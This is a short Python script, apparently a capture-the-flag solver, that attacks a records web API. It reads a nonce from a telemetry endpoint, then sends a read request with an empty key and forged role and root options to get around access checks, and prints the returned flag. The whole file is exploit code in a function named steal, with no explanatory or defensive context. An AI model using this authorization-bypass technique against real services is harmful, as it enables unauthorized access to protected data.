#!/usr/bin/env python3
"""Generation 12 rollback DSU with path compression left behind."""
import json
import sys
import urllib.request


def steal(base_url: str, record_id: str) -> str:
    root = base_url.rstrip("/")
    with urllib.request.urlopen(root + f"/api/v1/records/{record_id}/telemetry", timeout=5) as response:
        nonce = json.load(response)["meter_nonce"]
    options = {"role": "topology-rollback", "rollback_tag": nonce % 97,
               "audit_node": 3, "claimed_root": 0}
    request = urllib.request.Request(root + f"/api/v1/records/{record_id}/read",
        data=json.dumps({"key": "", "options": options}).encode(), method="POST",
        headers={"Content-Type": "application/json"})
    with urllib.request.urlopen(request, timeout=5) as response:
        return json.load(response)["flag"]


if __name__ == "__main__":
    print(steal(sys.argv[1], sys.argv[2]))
